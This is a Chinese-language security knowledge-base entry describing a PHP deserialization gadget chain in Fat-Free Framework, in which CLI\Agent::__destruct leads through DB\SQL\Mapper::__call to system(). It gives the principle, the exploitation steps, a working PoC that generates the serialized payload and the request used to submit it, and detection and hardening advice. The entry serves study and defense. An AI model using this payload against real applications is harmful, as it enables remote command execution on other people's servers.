---
id: web-php-deserialization-f3-cli-agent-destruct-mapper-call-system-rce
title: Fat-Free Framework POP 链：CLI\Agent::__destruct 回调调用 + DB\SQL\Mapper::__call 返回 system
type: scenario
domain: web
path: web/php/deserialization
technique: php-pop-chain-destruct-callable-call-arbitrary-callback
tags:
- php
- deserialization
- pop-chain
- magic-methods
- fat-free-framework
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V939
  verified_at: '2026-11-18T00:44:29+08:00'
  notes: 已对照原文与11张图片核对：CLI\Agent::__destruct 取 server->events['disconnect'] 执行 callable、fetch 中 server->read(socket)、DB\SQL\Mapper::__call 取 props[read]=system、socket='dir' 的最小 exp 与原文一致；CLI\WS 作数组首元素经 F3 autoloader require ws.php 的步骤有 base.php autoload 调用栈截图佐证；index.php 中 $f3->run() 与 base.php 证实为 Fat-Free Framework，原文未给版本故不填 affected_versions。修正“server 和 events 都是受保护属性”为 server 为 Agent 受保护属性、events 位于 server 对象上。未验证点：未在 F3 官方版本实机复现，官方类实现随版本可能变化。
url: /docs/web/php/deserialization/web-php-deserialization-f3-cli-agent-destruct-mapper-call-system-rce/
draft: false
kb_aliases:
- F3 POP 链
- CLI Agent __destruct 链
- DB SQL Mapper __call system
- webweb
---

## 一句话结论

在 Fat-Free Framework（F3）应用中存在 `unserialize()` 用户输入时，可构造对象链：`CLI\Agent::__destruct` 从 `$server->events['disconnect']` 取出 callable 并执行 → `CLI\Agent::fetch` 用可控的 `server` 对象调用不存在的 `read($socket)` → `DB\SQL\Mapper::__call` 从可控 `props` 数组取出 `system` 作为回调，并以 `socket` 为参数调用，最终执行任意命令。

## 原理

- **入口魔术方法**：`CLI\Agent::__destruct` 判断 `isset($this->server->events['disconnect']) && is_callable($func=$this->server->events['disconnect'])`，满足后执行 `$func($this)`。`server` 是 `CLI\Agent` 的受保护属性，`events` 位于 `server` 对象上（public/protected 属性均可由反序列化数据控制）；`is_callable` 接受 `[对象, '方法名']` 形式的数组。
- **中转方法**：把 `$func` 设为 `[某个 Agent 对象, 'fetch']`，`fetch()` 中执行 `$server=$this->server; $server->read($this->socket)`；`server` 与 `socket` 同样可控。
- **任意回调**：把 `fetch` 所属 Agent 的 `server` 设为 `DB\SQL\Mapper` 对象。Mapper 没有 `read` 方法，触发 `__call($func,$args)`：
  ```php
  return call_user_func_array(
      (array_key_exists($func,$this->props) ? $this->props[$func] : $this->$func),
      $args
  );
  ```
  `$this->props` 可控，`$func` 即 `'read'`，令 `props['read']='system'` 后 `call_user_func_array('system', ['dir'])` 立即以 `socket` 内容为参数执行命令。
- 整条链不需要可控的 `__destruct` 真正位于命令行入口执行的类上：反序列化时通过 `CLI\WS` 等类的自动加载把相关类文件包含进来（F3 autoloader 会 `require` 对应类文件），类定义后对象的析构在请求结束前触发。原文利用 `CLI\WS` 作为数组第一个元素来加载 `ws.php`，确保 `CLI\Agent`/`CLI\WS` 类可用。
- **成立条件**是 PHP 对象魔术方法执行顺序（反序列化 → autoload → 析构）与 F3 类中“可控属性 + 动态调用”代码的组合；这是典型的“对象注入 + gadget 链”，与框架漏洞本身无关，危害来自应用把用户输入交给 `unserialize()`。

## 触发条件

- 目标为使用 Fat-Free Framework（F3）类的 PHP 应用，存在 `unserialize($_GET['a'])` 一类把用户输入直接反序列化的代码。
- `CLI\Agent`、`CLI\WS`、`DB\SQL\Mapper` 等类可被自动加载（框架默认 autoloader 可按命名空间映射 `lib/cli/ws.php`、`lib/db/sql/mapper.php`）。
- 应用未使用 `allowed_classes` 白名单或签名机制限制反序列化类。
- PHP 版本支持 `__destruct`/`__call` 魔术方法（PHP 5.x/7.x 均可）；执行期 `system` 等函数未被禁用。

## 利用步骤

1. 下载/泄露源码后比对官方框架代码，确认 `unserialize` 入口与可用类（原文通过 readme 识别框架并从 GitHub 取官方源码做差异对比）。
2. 找 `__destruct`/`__wakeup` 入口：发现 `CLI\Agent::__destruct` 会执行攻击者可控的 callable。
3. 找会把可控对象方法当作回调调用的方法：`CLI\Agent::fetch` 中的 `$server->read($this->socket)`。
4. 找返回可控 callable 的 `__call`：`DB\SQL\Mapper::__call` 从 `$this->props[$func]` 取值后 `call_user_func_array`。
5. 组装对象图：
   - `DB\SQL\Mapper` 的 `props = ['read' => 'system']`；
   - 内层 `CLI\Agent` 的 `server = Mapper`，`socket = 'dir'`（要执行的命令）；
   - 外层 `Log`/`Image` 对象 `events = ['disconnect' => [内层 Agent, 'fetch']]`；
   - 触发析构的 `CLI\Agent` 的 `server = 外层对象`；
   - 数组首元素放一个 `CLI\WS` 实例以保证类文件被自动加载。
6. `serialize()` 后用 `urlencode()` 编码，作为 `a` 参数提交，等待请求结束触发析构，命令执行。

## PoC

```php
<?php
namespace DB\SQL {
    class Mapper {
        protected $props;
        public function __construct($props) { $this->props = $props; }
    }
}
namespace CLI {
    class Agent {
        protected $server; protected $socket;
        public function __construct($server, $socket) {
            $this->server = $server; $this->socket = $socket;
        }
    }
    class WS {
        protected $events = [];
        public function __construct($events) { $this->events = $events; }
    }
}
namespace {
    class Log {
        public $events = [];
        public function __construct($events) { $this->events = $events; }
    }
    // props['read'] = 'system'，对应 Mapper::__call('read', ['dir'])
    $mapper = new DB\SQL\Mapper(['read' => 'system']);
    // 内层 Agent：fetch() 中 $server->read('dir')
    $inner  = new CLI\Agent($mapper, 'dir');
    // 外层事件容器：disconnect => [内层 Agent, 'fetch']
    $log    = new Log(['disconnect' => [$inner, 'fetch']]);
    // 触发 __destruct 的 Agent
    $outer  = new CLI\Agent($log, '');
    // CLI\WS 用于自动加载 ws.php（类定义所在文件）
    $payload = [new CLI\WS(''), $outer];
    echo urlencode(serialize($payload));
}
```

提交：`GET /?a=<urlencode(serialize($payload))>`，析构时执行 `system('dir')`。

## 变体与关联

- 变体：`CLI\Agent::fetch` 可替换为同类中“取 `$this->server` 并调用其方法、参数可控”的其他方法（原文还列出 `CLI\DB\JIG\mapper::insert`、`erase` 等候选）；`__call` 返回值也可指向任意 PHP 函数而非 `system`。
- 变体：事件数组的键不限于 `disconnect`，同类析构/事件处理逻辑中其他 callable 槽位同样可用。
- 关联：[[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]、[[web-php-deserialization-call-tostring-set-get-variable-variable-file-read]]（同类魔术方法链构造思路）；框架特有的 gadget 链参见 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]、[[web-php-deserialization-laravel54-pendingbroadcast-validator-extensions-call-rce]]。
- 限制：链依赖 F3 的具体类实现与 autoloader 路径；不同 F3 版本类文件位置/方法可能变化，需按目标源码核对。

## 检测与防御

- 修复：禁止把用户输入直接交给 `unserialize()`；改用 `json_decode()` 等无对象注入的数据格式。
- 加固：必须反序列化时使用 `unserialize($data, ['allowed_classes' => [...]])` 白名单，或用 HMAC 签名保护序列化数据；F3 应用应避免暴露 `CLI\Agent`、`CLI\WS` 等 CLI 类到 web 端自动加载路径。
- 检测：请求参数中出现 `O:` / `a:` 序列化结构、`CLI\`、`CLI\\Agent`、`CLI\\WS`、`DB\\SQL\\Mapper`、`props`、`disconnect` 等特征；`urlencode` 后的 `%00%2A%00`（protected 属性名 NUL）也是强特征；应用日志出现 `unserialize()` 警告、`__PHP_Incomplete_Class` 或异常析构调用。
- 加固：`disable_functions` 禁用 `system`/`exec` 等（仅纵深防御）；web 进程最小权限；对 CLI 类所在目录限制 web 可加载性。
